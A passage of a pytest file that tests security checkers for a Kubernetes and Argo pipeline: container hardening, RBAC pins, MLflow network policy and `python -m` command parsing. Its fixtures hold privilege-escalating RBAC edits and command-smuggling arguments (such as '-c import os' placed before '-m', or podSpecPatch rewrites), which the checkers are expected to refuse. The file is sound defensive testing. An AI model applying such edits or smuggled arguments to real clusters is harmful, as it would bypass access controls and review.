    """YAML maps are unordered, so a container written `- image:` first is
    the same container as one written `- name:` first, and the hardening
    predicate reads both. The control is the same container with its
    securityContext removed, which must still be refused."""
    mod = _infra_module()
    rel = "k8s/fleet.yaml"
    original = mod._text(rel)
    name_first = ("        - name: robot\n"
                  "          image: IMAGE_URI@sha256:IMAGE_DIGEST\n")
    image_first = ("        - image: IMAGE_URI@sha256:IMAGE_DIGEST\n"
                   "          name: robot\n")
    assert original.count(name_first) == 1
    try:
        mod._OVERRIDES[rel] = original.replace(name_first, image_first)
        assert mod.every_workload_container_is_hardened() is True, (
            "a hardened container written image-first was refused")
        lines = original.replace(name_first, image_first).splitlines(True)
        at = lines.index("          securityContext:\n")
        end = at + 1
        while end < len(lines) and lines[end].startswith("            "):
            end += 1
        mod._OVERRIDES[rel] = "".join(lines[:at] + lines[end:])
        assert mod.every_workload_container_is_hardened() is False, (
            "an image-first container with no securityContext was accepted")
    finally:
        mod._OVERRIDES.clear()


def test_data_labels_and_image_volumes_are_not_read_as_workload_fields():
    """A ConfigMap's data, a label and an image volume are not containers or
    escalation fields, and both checkers accept them. The control is the same
    `add` under a container's `capabilities`, which must still be refused."""
    mod = _infra_module()
    k8s = _load_script("check_k8s_commands")
    rel = "k8s/data.yaml"
    data = ("apiVersion: v1\nkind: ConfigMap\nmetadata:\n"
            "  name: settings\n  namespace: fleetrb\n"
            "  labels:\n    privileged: \"true\"\n    image: label\n"
            "data:\n  add: NET_ADMIN\n  privileged: \"true\"\n"
            "  image: not-a-container\n  seccompProfile: Unconfined\n"
            "  podSpecPatch: text\n  serviceAccountName: deployer\n"
            "  args: \"--port=5000\"\n")
    stored = ("apiVersion: v1\nkind: Secret\nmetadata:\n"
              "  name: s\n  namespace: fleetrb\n"
              "  annotations: {privileged: \"true\", image: a}\n"
              "stringData: {privileged: \"true\", image: x, "
              "args: \"--port=2\"}\n"
              "binaryData: {hostNetwork: dHJ1ZQ==, args: \"--port=3\"}\n")
    listed = ("apiVersion: v1\nkind: List\nitems:\n"
              "  - apiVersion: v1\n    kind: ConfigMap\n"
              "    metadata: {name: listed, namespace: fleetrb}\n"
              "    data: {privileged: \"true\", image: x, "
              "args: \"--port=1\"}\n")
    volume = ("apiVersion: v1\nkind: Pod\nmetadata:\n  name: p\n"
              "spec:\n  securityContext:\n    seccompProfile:\n"
              "      type: RuntimeDefault\n"
              "  volumes:\n    - name: weights\n      image:\n"
              "        reference: r@sha256:aa\n")
    try:
        mod._CREATED[rel] = (data + "---\n" + volume + "---\n" + listed
                             + "---\n" + stored)
        assert mod.every_workload_container_is_hardened() is True, (
            "a ConfigMap's data, a label or an image volume was read as a "
            "workload field")
        assert mod.only_the_promote_step_runs_as_release() is True, (
            "a ConfigMap's data key serviceAccountName was read as an account")
        mod._CREATED[rel] = data.replace(
            "\ndata:\n", "\nspec:\n  containers:\n    - name: c\n"
            "      image: r@sha256:aa\n      securityContext:\n"
            "        allowPrivilegeEscalation: false\n"
            "        readOnlyRootFilesystem: true\n"
            "        runAsNonRoot: true\n"
            "        seccompProfile: {type: RuntimeDefault}\n"
            "        capabilities:\n          add: [NET_ADMIN]\n"
            "data:\n", 1)
        assert mod.every_workload_container_is_hardened() is False, (
            "a capability added under a container's capabilities was accepted")
    finally:
        mod._CREATED.clear()
    assert k8s._containers(data) == [], (
        "the command check read a ConfigMap's data as a container")
    assert k8s._containers(listed) == [], (
        "the command check read a listed ConfigMap's data as a container")
    assert k8s._containers(stored) == [], (
        "the command check read a Secret's data or annotations as a container")


def test_a_mapping_key_that_is_not_a_scalar_is_refused_by_both_checkers():
    """A sequence used as a key is a manifest neither checker can read, and
    each says so with the ValueError its main() reports, not a TypeError
    past it."""
    text = "apiVersion: v1\nkind: ConfigMap\ndata:\n  ? [a, b]\n  : c\n"
    mod = _infra_module()
    try:
        mod._CREATED["k8s/odd.yaml"] = text
        with pytest.raises(ValueError, match="not a scalar"):
            mod._manifest("k8s/odd.yaml")
    finally:
        mod._CREATED.clear()
    with pytest.raises(ValueError, match="not a scalar"):
        _load_script("check_k8s_commands")._containers(text)


def test_the_resume_check_reads_a_repinned_rbac_file(monkeypatch):
    """The digest pin refuses any edit to k8s/rbac.yaml; once a maintainer
    re-pins an edited file, the reading of its grants is what still holds
    the claim. Each edit below is re-pinned, and each is still refused: the
    approver Role bound as a ClusterRole, the binding given to another group,
    and a Role other than workflow-approver granting create, update, patch or
    "*" on workflows, or patch on "*", a ClusterRole and a ClusterRoleBinding;
    the control, the shipped file re-pinned, is accepted."""
    import hashlib
    mod = _infra_module()
    rel = "k8s/rbac.yaml"
    original = mod._text(rel)
    edits = [
        ("  kind: Role\n  name: workflow-approver\n",
         "  kind: ClusterRole\n  name: workflow-approver\n"),
        ("    name: fleetrb-approvers\n", "    name: everyone\n"),
        ('    resources: ["workflowtaskresults"]\n    verbs: ["create", "patch"]',
         '    resources: ["workflowtaskresults", "workflows"]\n'
         '    verbs: ["create"]'),
        ('    resources: ["workflowtaskresults"]\n    verbs: ["create", "patch"]',
         '    resources: ["workflows"]\n    verbs: ["update"]'),
        ('    resources: ["workflowtaskresults"]\n    verbs: ["create", "patch"]',
         '    resources: ["workflows"]\n    verbs: ["patch"]'),
        ('    resources: ["workflowtaskresults"]\n    verbs: ["create", "patch"]',
         '    resources: ["workflows"]\n    verbs: ["*"]'),
        ('    resources: ["workflowtaskresults"]\n    verbs: ["create", "patch"]',
         '    resources: ["*"]\n    verbs: ["patch"]'),
        ("kind: Role\nmetadata:\n  name: argo-executor\n",
         "kind: ClusterRole\nmetadata:\n  name: argo-executor\n"),
        ("kind: RoleBinding\nmetadata:\n  name: argo-executor\n",
         "kind: ClusterRoleBinding\nmetadata:\n  name: argo-executor\n"),
    ]
    try:
        for before, after in [("", "")] + edits:
            assert original.count(before) >= 1, before
            text = original.replace(before, after, 1) if before else original
            mod._OVERRIDES[rel] = text
            monkeypatch.setattr(mod, "EXPECTED_RBAC_SHA256",
                                hashlib.sha256(text.encode()).hexdigest())
            assert mod.only_the_approver_group_may_resume() is (not before), (
                before or "the shipped file, re-pinned")
    finally:
        mod._OVERRIDES.clear()


def test_the_permitted_volume_sources_are_exactly_the_four_named():
    """The hardening claim rests on this set: none of its members reaches the
    node, a disk or a credential, and a source added to it is a decision this
    test makes visible."""
    mod = _infra_module()
    assert mod._PERMITTED_VOLUMES == {"emptyDir", "configMap",
                                      "downwardAPI", "image"}


def test_an_unrelated_argo_object_is_reported_as_unreadable():
    """An Argo object beside the Workflow is a set the Workflow predicates do
    not read, so each says it cannot check the tree rather than report a
    property of the Workflow false."""
    mod = _infra_module()
    try:
        mod._CREATED["k8s/events.yaml"] = (
            "apiVersion: argoproj.io/v1alpha1\nkind: EventSource\n"
            "metadata: {name: e, namespace: fleetrb}\n")
        for predicate in (
                mod.the_promote_step_runs_as_release_and_approval_suspends,
                mod.only_the_promote_step_runs_as_release,
                mod.the_workflow_names_an_executor_account):
            with pytest.raises(ValueError, match="argoproj.io objects"):
                predicate()
    finally:
        mod._CREATED.clear()


def test_an_edit_to_the_pinned_rbac_file_is_reported_as_unpinned():
    """A changed k8s/rbac.yaml is a file the pin does not describe, and the
    check says that, not that the approver claim is false."""
    mod = _infra_module()
    rel = "k8s/rbac.yaml"
    try:
        mod._OVERRIDES[rel] = mod._text(rel) + "\n# a note\n"
        with pytest.raises(ValueError, match="EXPECTED_RBAC_SHA256"):
            mod.only_the_approver_group_may_resume()
    finally:
        mod._OVERRIDES.clear()


def test_an_edit_to_the_pinned_networkpolicy_file_is_reported_as_unpinned():
    """A changed k8s/networkpolicy.yaml is a file the pin does not describe,
    and the check says that, not that the MLflow claim is false."""
    mod = _infra_module()
    rel = "k8s/networkpolicy.yaml"
    try:
        mod._OVERRIDES[rel] = mod._text(rel) + "\n# a note\n"
        with pytest.raises(ValueError, match="EXPECTED_NETPOL_SHA256"):
            mod.only_the_pipelines_pods_reach_mlflow()
    finally:
        mod._OVERRIDES.clear()


def test_an_unlisted_kind_is_reported_as_unreadable():
    """An object of a kind PERMITTED_KINDS does not name may or may not be
    namespaced, so both checks that read the namespace say they cannot judge
    the tree rather than report its claims false."""
    mod = _infra_module()
    try:
        mod._CREATED["k8s/settings.yaml"] = (
            "apiVersion: v1\nkind: ConfigMap\n"
            "metadata: {name: settings, namespace: fleetrb}\n")
        for predicate in (mod.the_namespace_enforces_restricted_pod_security,
                          mod.only_the_pipelines_pods_reach_mlflow):
            with pytest.raises(ValueError, match="not judged"):
                predicate()
    finally:
        mod._CREATED.clear()


def test_an_api_version_that_is_not_a_string_is_refused():
    """An apiVersion written as a list or a mapping is a manifest the reader
    cannot read, and it says so with the ValueError main() reports, not a
    TypeError past it."""
    mod = _infra_module()
    try:
        for version in ("[v1]", "{v: 1}"):
            mod._CREATED["k8s/odd.yaml"] = (
                "apiVersion: %s\nkind: ServiceAccount\n"
                "metadata: {name: odd, namespace: fleetrb}\n" % version)
            with pytest.raises(ValueError, match="apiVersion is not a string"):
                mod._k8s_documents()
    finally:
        mod._CREATED.clear()


def test_kubernetes_defaults_written_out_keep_the_mlflow_and_approval_claims():
    """Values that change neither which pods reach MLflow nor whether promote
    waits for approval (the Service type ClusterIP, sessionAffinity None,
    internalTrafficPolicy Cluster, a port's name, protocol TCP and a
    targetPort equal to the port, a label on the MLflow Deployment itself,
    dnsPolicy ClusterFirst, a Workflow deadline and a promote retry), written
    out or left out leave each check holding the tree, and a port name or the
    Service type written before or after the rest leaves every MLflow
    falsifier aimed at text that is still there."""
    mod = _infra_module()
    benign = [
        ("k8s/mlflow.yaml", "  name: mlflow\n  namespace: fleetrb\nspec:\n"
         "  replicas: 1", "  name: mlflow\n  namespace: fleetrb\n"
         "  labels:\n    app: mlflow\nspec:\n  replicas: 1"),
        ("k8s/mlflow.yaml", "spec:\n  selector:\n    app: mlflow\n",
         "spec:\n  type: ClusterIP\n  selector:\n    app: mlflow\n"),
        ("k8s/mlflow.yaml", "    - port: 5000\n      targetPort: 5000\n",
         "    - name: http\n      port: 5000\n      protocol: TCP\n"
         "      targetPort: 5000\n"),
        ("k8s/mlflow.yaml", "    - port: 5000\n      targetPort: 5000\n",
         "    - port: 5000\n"),
        ("k8s/mlflow.yaml", "      targetPort: 5000\n",
         "      targetPort: 5000\n  type: ClusterIP\n  sessionAffinity: None\n"
         "  internalTrafficPolicy: Cluster\n"),
        ("k8s/fleet.yaml", "      serviceAccountName: robot\n",
         "      serviceAccountName: robot\n      dnsPolicy: ClusterFirst\n"),
        ("k8s/pipeline-workflow.yaml", "  entrypoint: pipeline\n",
         "  entrypoint: pipeline\n  activeDeadlineSeconds: 3600\n"),
        ("k8s/pipeline-workflow.yaml",
         "    - name: promote\n      serviceAccountName: release\n",
         "    - name: promote\n      retryStrategy: {limit: 2}\n"
         "      serviceAccountName: release\n"),
    ]
    try:
        for rel, before, after in benign:
            text = mod._text(rel)
            assert text.count(before) == 1, (rel, before)
            mod._OVERRIDES[rel] = text.replace(before, after)
            assert mod.only_the_pipelines_pods_reach_mlflow(), after
            assert mod.the_promote_step_runs_as_release_and_approval_suspends(), after
            mod._OVERRIDES.clear()
    finally:
        mod._OVERRIDES.clear()
    text = mod._text("k8s/mlflow.yaml")
    spellings = [
        text.replace("    - port: 5000\n", "    - name: http\n      port: 5000\n"),
        text.replace("spec:\n  selector:\n    app: mlflow\n",
                     "spec:\n  type: ClusterIP\n  selector:\n    app: mlflow\n"),
        text.replace("      targetPort: 5000\n",
                     "      targetPort: 5000\n  type: ClusterIP\n"),
    ]
    assert all(spelled != text for spelled in spellings)
    [aimed] = [f for name, _, _, _, f in mod.INVARIANTS
               if name == "only the pipeline's pods reach MLflow"]
    for spelled in spellings:
        for rel, before, _ in aimed:
            if rel == "k8s/mlflow.yaml" and before is not None:
                assert spelled.count(before) == 1, (before, spelled)


def test_the_mlflow_client_label_counts_only_where_it_reaches_a_pod():
    """The client label on a Deployment's own metadata reaches no pod and
    leaves the check holding; the same label on its pod template admits the
    fleet to MLflow and fails it."""
    mod = _infra_module()
    rel = "k8s/fleet.yaml"
    label = '        fleetrb.io/mlflow-client: "true"\n'
    text = mod._text(rel)
    own = text.replace("  name: fleet\n  namespace: fleetrb\n",
                       "  name: fleet\n  namespace: fleetrb\n  labels:\n"
                       + label[4:], 1)
    template = text.replace("      labels:\n        app: robot\n",
                            "      labels:\n        app: robot\n" + label, 1)
    assert own != text and template != text
    try:
        mod._OVERRIDES[rel] = own
        assert mod.only_the_pipelines_pods_reach_mlflow()
        mod._OVERRIDES[rel] = template
        assert not mod.only_the_pipelines_pods_reach_mlflow()
    finally:
        mod._OVERRIDES.clear()


def test_a_pods_own_labels_count_where_a_pod_is_permitted(monkeypatch):
    """A Pod's own labels select it, so once Pod is a permitted kind a bare
    Pod labeled app: mlflow is a second MLflow server, and one carrying the
    client label is a second MLflow client."""
    mod = _infra_module()
    monkeypatch.setattr(mod, "PERMITTED_KINDS",
                        mod.PERMITTED_KINDS | {("v1", "Pod")})
    assert mod.only_the_pipelines_pods_reach_mlflow()
    try:
        mod._CREATED["k8s/pod.yaml"] = (
            "apiVersion: v1\nkind: Pod\nmetadata:\n  name: shadow\n"
            "  namespace: fleetrb\n  labels: {app: mlflow}\nspec:\n"
            "  containers:\n    - name: shadow\n"
            "      image: IMAGE_URI@sha256:IMAGE_DIGEST\n")
        assert not mod.only_the_pipelines_pods_reach_mlflow()
        mod._CREATED["k8s/pod.yaml"] = (
            "apiVersion: v1\nkind: Pod\nmetadata:\n  name: caller\n"
            "  namespace: fleetrb\n  labels: {fleetrb.io/mlflow-client: 'true'}\n"
            "spec:\n  automountServiceAccountToken: false\n"
            "  containers:\n    - name: caller\n"
            "      image: IMAGE_URI@sha256:IMAGE_DIGEST\n")
        assert not mod.only_the_pipelines_pods_reach_mlflow()
    finally:
        mod._CREATED.clear()


def test_a_template_name_that_is_not_a_string_is_refused():
    """A template named by a list or a mapping is a Workflow the approval
    check cannot read, and it says so with the ValueError main() reports,
    not a TypeError past it. A second template under a name already used
    fails the check, even one identical to the first."""
    mod = _infra_module()
    rel = "k8s/pipeline-workflow.yaml"
    try:
        for name in ("[approve]", "{a: 1}"):
            mod._OVERRIDES[rel] = mod._text(rel).replace(
                "    - name: approve\n", "    - name: %s\n" % name, 1)
            with pytest.raises(ValueError, match="name is not a string"):
                mod.the_promote_step_runs_as_release_and_approval_suspends()
        mod._OVERRIDES.clear()
        approve = "    - name: approve\n      suspend: {}\n"
        assert mod._text(rel).count(approve) == 1
        mod._OVERRIDES[rel] = mod._text(rel).replace(approve, approve + "\n" + approve, 1)
        assert not mod.the_promote_step_runs_as_release_and_approval_suspends()
    finally:
        mod._OVERRIDES.clear()
    assert mod.the_promote_step_runs_as_release_and_approval_suspends()


def test_the_permitted_kinds_are_exactly_the_nine_named():
    """The namespace claims rest on this set: every member but the Namespace
    is namespaced, and a kind added to it is a decision this test makes
    visible."""
    mod = _infra_module()
    assert mod.PERMITTED_KINDS == {
        ("v1", "Namespace"), ("v1", "ServiceAccount"), ("v1", "Secret"),
        ("v1", "Service"), ("apps/v1", "Deployment"),
        ("rbac.authorization.k8s.io/v1", "Role"),
        ("rbac.authorization.k8s.io/v1", "RoleBinding"),
        ("networking.k8s.io/v1", "NetworkPolicy"),
        ("argoproj.io/v1alpha1", "Workflow")}


def test_the_workflow_carries_exactly_the_fields_named():
    """The approval claim rests on these lists: no spec field or template
    field outside them adds a step, a cache or a source of code, and a field
    added to either is a decision this test makes visible."""
    mod = _infra_module()
    assert mod.WORKFLOW_SPEC_FIELDS == {
        "serviceAccountName", "automountServiceAccountToken", "executor",
        "entrypoint", "securityContext", "templates",
        "activeDeadlineSeconds"}
    assert mod.TEMPLATE_OPTIONS == {
        "retryStrategy", "activeDeadlineSeconds"}
    assert mod.TEMPLATE_FIELDS == {
        "pipeline": {"name", "steps"},
        "train": {"name", "metadata", "container"},
        "evaluate": {"name", "metadata", "container"},
        "register": {"name", "metadata", "container"},
        "approve": {"name", "suspend"},
        "promote": {"name", "serviceAccountName", "container"}}


def test_a_module_is_read_only_where_python_reads_it():
    """`-m` names a module where Python reads it: after the interpreter and
    any options that only set a flag. A `-c`, a script, `-` or an unknown
    long option before it runs something else, and the command is reported;
    in args: a leading interpreter is a script path. Each list element is
    one argument, commas and all."""
    mod = _load_script("check_k8s_commands")
    for command in ("python3 -m fleet.entrypoint",
                    "python3 -u -m fleet.entrypoint",
                    "python3 -I -m fleet.entrypoint",
                    "python3 -X dev -m fleet.entrypoint",
                    "python3 -Xdev -W ignore -m fleet.entrypoint",
                    "python3 -uB -m fleet.entrypoint",
                    "python3 -um fleet.entrypoint",
                    "python3 -mfleet.entrypoint",
                    "python3 --check-hash-based-pycs default -m fleet.entrypoint",
                    "python3 --check-hash-based-pycs always -m fleet.entrypoint",
                    "python3 --check-hash-based-pycs never -m fleet.entrypoint",
                    "python -m fleet.entrypoint"):
        assert mod.module_of(command.split()) == "fleet.entrypoint", command
    for letter in "bBdEiIOPqRsSuvx":
        assert mod.module_of(["python3", "-" + letter, "-m", "fleet.entrypoint"]) == \
            "fleet.entrypoint", letter
    assert mod.module_of(["python3", "-W", "ignore,default", "-m",
                          "fleet.entrypoint"]) == "fleet.entrypoint"
    assert mod.module_of(["-m", "fleet.entrypoint"],
                         interpreter=False) == "fleet.entrypoint"
    for command in ("python3 -c import -m registry.entrypoint",
                    "python3 -c -m registry.entrypoint",
                    "python3 fleet/x.py -m registry.entrypoint",
                    "python3 - -m registry.entrypoint",
                    "python3 -- -m registry.entrypoint",
                    "python3 -h -m registry.entrypoint",
                    "python3 --version -m registry.entrypoint",
                    "python3 --check-hash-based-pycs -m registry.entrypoint",
                    "python3 --check-hash-based-pycs bogus -m registry.entrypoint",
                    "-m registry.entrypoint",
                    "/bin/sh -m registry.entrypoint"):
        assert mod.module_of(command.split()) is None, command
    assert mod.module_of(["python3", "-m", "registry.entrypoint"],
                         interpreter=False) is None
    # A comma inside one argument does not split it: Python reads the -W
    # value whole and runs the module after it.
    assert mod.module_of(["python3", "-W", "ignore,-m,registry.entrypoint",
                          "-m", "fleet.entrypoint"]) == "fleet.entrypoint"
    assert mod.module_of(["python3", "-X", "dev,-m",
                          "fleet.entrypoint"]) is None
    assert mod.module_of(["python3,-m,fleet.entrypoint"]) is None
    assert mod.unexamined(
        'command: ["python3,-m,fleet.entrypoint"]\n') == [
            "python3,-m,fleet.entrypoint"]
    assert mod.modules(
        'command: ["python3", "-W", "ignore,-m,registry.entrypoint",'
        ' "-m", "fleet.entrypoint"]\n') == ["fleet.entrypoint"]
    assert mod.unexamined(
        'command: ["python3", "-u"]\nargs: ["-m", "registry.entrypoint"]\n'
    ) == []
    assert mod.unexamined(
        'command: ["python3"]\n'
        'args: ["python3", "-m", "registry.entrypoint"]\n') == ["python3"]
    assert mod.modules(
        'command: ["python3"]\n'
        'args: ["python3", "-m", "registry.entrypoint"]\n') == []
    assert mod.modules(
        'command: ["python3", "-m", "fleet.entrypoint"]\n'
        'args: ["-m", "registry.entrypoint"]\n') == ["fleet.entrypoint"]
    assert mod.modules('args: ["-m", "registry.entrypoint"]\n') == [
        "registry.entrypoint"]
    assert mod.unexamined(
        'command: ["python3", "-c", "import os", "-m", "registry.entrypoint"]\n'
    ) == ["python3, -c, import os, -m, registry.entrypoint"]
    assert mod.unexamined(
        'command: ["python3"]\n'
        'args: ["-c", "import os", "-m", "registry.entrypoint"]\n'
    ) == ["python3"]


def test_the_command_check_fails_on_a_missing_module_named_in_args(
        tmp_path, capsys):
    """A module named only in `args:` after a bare interpreter is the module
    the container runs, and the check fails when it does not exist."""
    mod = _load_script("check_k8s_commands")
    (tmp_path / "job.yaml").write_text(
        "spec:\n  containers:\n    - name: job\n"
        "      image: x@sha256:y\n"
        '      command: ["python3"]\n'
        '      args: ["-m", "fleet.does_not_exist"]\n')
    mod.K8S = tmp_path
    with pytest.raises(SystemExit) as stop:
        mod.main()
    assert stop.value.code == 1
    said = capsys.readouterr().out
    assert "fleet.does_not_exist does not exist and is not declared" in said
    assert "checked 1 module name(s)" in said, said


def test_the_command_check_fails_on_a_declaration_stale_in_either_direction(
        tmp_path, capsys, monkeypatch):
    """A declared-unimplemented module that now exists, and a declared one no
    manifest names, each fail the check; with neither, its sentence counts
    what resolves by asking the tree."""
    mod = _load_script("check_k8s_commands")
    mod.K8S = tmp_path
    (tmp_path / "job.yaml").write_text(
        "spec:\n  containers:\n    - name: job\n      image: x@sha256:y\n"
        "      command: [python3, -m, registry.store]\n")
    monkeypatch.setattr(mod, "UNIMPLEMENTED", {"registry.store"})
    with pytest.raises(SystemExit) as stop:
        mod.main()
    assert stop.value.code == 1
    assert "registry.store is declared unimplemented and now exists" in capsys.readouterr().out
    monkeypatch.setattr(mod, "UNIMPLEMENTED", {"trainer.ghost"})
    with pytest.raises(SystemExit) as stop:
        mod.main()
    assert stop.value.code == 1
    said = capsys.readouterr().out
    assert "trainer.ghost is declared unimplemented and no manifest names it any more" in said
    monkeypatch.setattr(mod, "UNIMPLEMENTED", set())
    mod.main()
    said = " ".join(capsys.readouterr().out.split())
    assert "1 of the 1 module name(s) the manifests' commands give resolve" in said, said
    assert "and 0 are declared unimplemented" in said, said
    monkeypatch.setattr(mod, "ROOT", tmp_path)
    (tmp_path / "pkg").mkdir()
    (tmp_path / "pkg" / "__main__.py").write_text("")
    assert mod.resolves("pkg") and not mod.resolves("job"), "a package runs through its __main__.py"


def test_a_module_name_python_cannot_import_resolves_to_nothing():
    """`python -m` imports only a dotted name of identifiers, so a path, an
    empty part or a leading or trailing dot resolves to nothing even where
    the file it spells exists."""
    mod = _load_script("check_k8s_commands")
    assert mod.resolves("experiments.m1_rollback")
    for name in ("experiments/m1_rollback", "experiments..m1_rollback",
                 ".experiments.m1_rollback", "experiments.m1_rollback.",
                 "experiments.m1-rollback"):
        assert not mod.resolves(name), name


def test_the_command_check_cannot_read_an_argument_that_is_not_a_string(
        tmp_path, capsys):
    """Kubernetes takes command and args as lists of strings; a number, a
    null or a YAML boolean in one is a manifest this check reports it cannot
    read, not one it reads as the text of that value."""
    mod = _load_script("check_k8s_commands")
    mod.K8S = tmp_path
    for value in ("5", "~", "on"):
      for body in ("      command: [python3, -m, fleet.entrypoint, %s]\n",
                   "      command: [python3, -m, fleet.entrypoint]\n      args: [%s]\n"):
        (tmp_path / "job.yaml").write_text(
            "spec:\n  containers:\n    - name: job\n"
            "      image: x@sha256:y\n" + body % value)
        with pytest.raises(SystemExit) as stop:
            mod.main()
        assert stop.value.code == 1
        said = capsys.readouterr().out
        assert "element that is not a string" in said, (body, said)
        assert "so this check cannot read it" in said, said
    (tmp_path / "job.yaml").write_text(
        "spec:\n  containers:\n    - name: job\n      image: x@sha256:y\n"
        "      command: python3 -m fleet.entrypoint\n")
    with pytest.raises(SystemExit) as stop:
        mod.main()
    assert stop.value.code == 1
    said = capsys.readouterr().out
    assert "a command or args that is not a list" in said and "cannot read it" in said, said


def test_a_merge_key_is_refused_by_both_checkers():
    """kubectl expands `<<`; neither loader does, so each refuses it by name
    and does not read a mapping the cluster would read differently."""
    text = ("apiVersion: v1\nkind: ConfigMap\nmetadata: &m {name: a}\n"
            "data:\n  <<: {x: y}\n")
    mod = _infra_module()
    try:
        mod._CREATED["k8s/merged.yaml"] = text
        with pytest.raises(ValueError, match="merge key"):
            mod._manifest("k8s/merged.yaml")
    finally:
        mod._CREATED.clear()
    with pytest.raises(ValueError, match="merge key"):
        _load_script("check_k8s_commands")._containers(text)


def test_two_objects_of_one_kind_and_name_are_refused():
    """kubectl keeps the last of two objects sharing kind, namespace and
    name, so the reader refuses the pair, in one file or two, and still
    reads two objects that differ in any one of the three."""
    mod = _infra_module()
    account = ("apiVersion: v1\nkind: ServiceAccount\n"
               "metadata: {name: %s, namespace: %s}\n")
    try:
        mod._CREATED["k8s/zz-again.yaml"] = account % ("robot", "fleetrb")
        with pytest.raises(ValueError, match="both declare"):
            mod._k8s_documents()
        mod._CREATED["k8s/zz-again.yaml"] = (account % ("other", "fleetrb")
                                             + "---\n"
                                             + account % ("other", "elsewhere"))
        assert len([d for _, d in mod._k8s_documents()
                    if _at_name(d) == "other"]) == 2
    finally:
        mod._CREATED.clear()


def _at_name(doc):
    return (doc.get("metadata") or {}).get("name")


def test_a_list_item_with_no_kind_is_refused():
    """kubectl applies each item of a list as an object of its own, so the
    reader expands them, and an item with no kind is one it cannot place."""
    mod = _infra_module()
    try:
        mod._CREATED["k8s/listed.yaml"] = (
            "apiVersion: v1\nkind: List\nitems:\n"
            "  - apiVersion: v1\n    kind: ServiceAccount\n"
            "    metadata: {name: listed, namespace: fleetrb}\n")
        kinds = [(rel, d["kind"]) for rel, d in mod._k8s_documents()
                 if rel == "k8s/listed.yaml"]
        assert kinds == [("k8s/listed.yaml", "ServiceAccount")], kinds
        mod._CREATED["k8s/listed.yaml"] = (
            "apiVersion: v1\nkind: List\nitems:\n"
            "  - metadata: {name: nokind}\n")
        with pytest.raises(ValueError, match="no kind"):
            list(mod._k8s_documents())
    finally:
        mod._CREATED.clear()


def test_a_pod_rewrite_is_refused_by_the_command_check():
    """A command carried in podSpecPatch or templateDefaults is applied by
    Argo and written nowhere the check reads, so the manifest is refused."""
    k8s = _load_script("check_k8s_commands")
    for field, value in (
            ("podSpecPatch",
             "'{\"containers\": [{\"name\": \"main\", "
             "\"command\": [\"python3\", \"-m\", \"ghost\"]}]}'"),
            ("templateDefaults",
             "{container: {command: [python3, -m, ghost]}}")):
        text = ("apiVersion: argoproj.io/v1alpha1\nkind: Workflow\n"
                "spec:\n  %s: %s\n" % (field, value))
        with pytest.raises(ValueError, match=field):
            k8s._containers(text)
    for field, value in (
            ("manifest", "|\n        kind: Pod\n        spec:\n          containers:\n"
                         "          - {name: m, image: x, command: [python3, -m, ghost]}"),
            ("manifestFrom", "{artifact: {name: pod}}")):
        text = ("apiVersion: argoproj.io/v1alpha1\nkind: Workflow\nspec:\n  templates:\n"
                "  - name: t\n    resource:\n      action: create\n      %s: %s\n" % (field, value))
        with pytest.raises(ValueError, match="carries %s, an object" % field):
            k8s._containers(text)


def test_the_heredoc_scanners_only_advance_on_a_real_index(monkeypatch):
    """Both HCL scanners set their index only from an advancing index.

    `if end is not None: i = end` would trust the value to be an index. A
    `_skip_heredoc` neutralized to `return True` satisfies `True is not None`,
    so the scan index would be reset to 1 on every heredoc and the
    accumulator would grow without bound.

    Patched at the binding the code resolves. `_heredoc_jump` calls the module
    global `_skip_heredoc`, so `mod._skip_heredoc` is what matters; patching
    anything else would leave the real function in place and this test would
    pass against a no-op.
    """
    mod = _infra_module()
    text = 'x = <<EOT\nbody\nEOT\n'

    real = mod._heredoc_jump(text, 4)
    assert isinstance(real, int) and real > 4, (
        "the unpatched helper no longer returns an advancing index, so the "
        "refusals below prove nothing: %r" % (real,))

    # Every value that is not an advancing index is refused. `True` is the one
    # that caused the outage; `0`, `4` and a negative are the other ways a
    # loop fails to progress, and a bare `is not None` accepts all four.
    for bad in (True, 0, 4, -1, "4", 3.9):
        monkeypatch.setattr(mod, "_skip_heredoc", lambda t, i, _b=bad: _b)
        assert mod._heredoc_jump(text, 4) is None, (
            "%r was accepted as a place to continue scanning from 4" % (bad,))

    # The scanners terminate with the helper neutralized, which is the
    # property the outage was the absence of. Asserted on the real
    # terraform/variables.tf, because a two-line fixture terminates either way.
    #
    # The bound keeps this safe. This block neutralizes the helper and then
    # runs the loop whose non-termination is the defect. If the guard above
    # ever regresses, the loop does not fail here; it spins, appending to
    # `out` forever, until memory runs out. A test for an unbounded loop
    # that is itself unbounded reproduces the failure instead of reporting
    # it.
    #
    # The bound is a call counter and not a clock. A wall-clock timeout is not
    # a bound on memory, and bounding it with a subprocess would add
    # `subprocess` to this file, moving the published bandit B404 figure for a
    # reason that has nothing to do with the tree. A counting spy needs no
    # import and bounds the loop absolutely, because a correct scanner probes
    # each `<<` exactly once, so the cap is never approached, and a regressed
    # one re-probes a single index forever and trips it on the very next call.
    # An unbounded hang becomes a loud failure.
    root = pathlib.Path(__file__).resolve().parent.parent
    hcl = (root / "terraform" / "variables.tf").read_text()
    assert "<<" in hcl, "variables.tf has no heredoc, so this proves nothing"
    openings = hcl.count("<<")

    def _bounded_true(calls=[0], cap=openings * 4 + 16):
        def spy(text, i):
            calls[0] += 1
            if calls[0] > cap:
                raise AssertionError(
                    "the scanner probed _skip_heredoc %d times for a file "
                    "with %d heredoc openings, so it is not advancing: the "
                    "`type(end) is int and end > i` guard in _heredoc_jump "
                    "has regressed and this loop no longer terminates"
                    % (calls[0], openings))
            return True
        return spy

    # 1. The comment blanker.
    monkeypatch.setattr(mod, "_skip_heredoc", _bounded_true())
    blanked = mod._without_hcl_comments(hcl)
    assert len(blanked) == len(hcl), (
        "the blanker must preserve length; with the helper neutralized it "
        "used to grow without bound instead")

    # 2. And the brace counter. Both scanners take their index from
    #    _heredoc_jump and the docstring above says "both", so the brace
    #    counter is run too: a regression reached through `_hcl_blocks` needs
    #    an assertion in front of it.
    monkeypatch.setattr(mod, "_skip_heredoc", _bounded_true())
    blocks = mod._hcl_blocks(hcl, "variable")
    assert isinstance(blocks, list), (
        "the brace counter did not return a list of blocks: %r" % (blocks,))

    # 3. And the bound is itself proved to fire, because a bound that has
    #    never stopped anything is a comment. The refusals in part 1 above
    #    guard `_heredoc_jump` and would fail FIRST if its guard regressed,
    #    so simply breaking the guard never exercises the cap. The failure
    #    form is therefore reproduced directly here: a `_heredoc_jump` that
    #    accepts whatever `_skip_heredoc` returns, the `is not None` shape.
    #    What must happen is a loud failure and not a hang.
    def _jump_accepting_any_non_none(text, i):
        end = mod._skip_heredoc(text, i)
        return end if end is not None else None

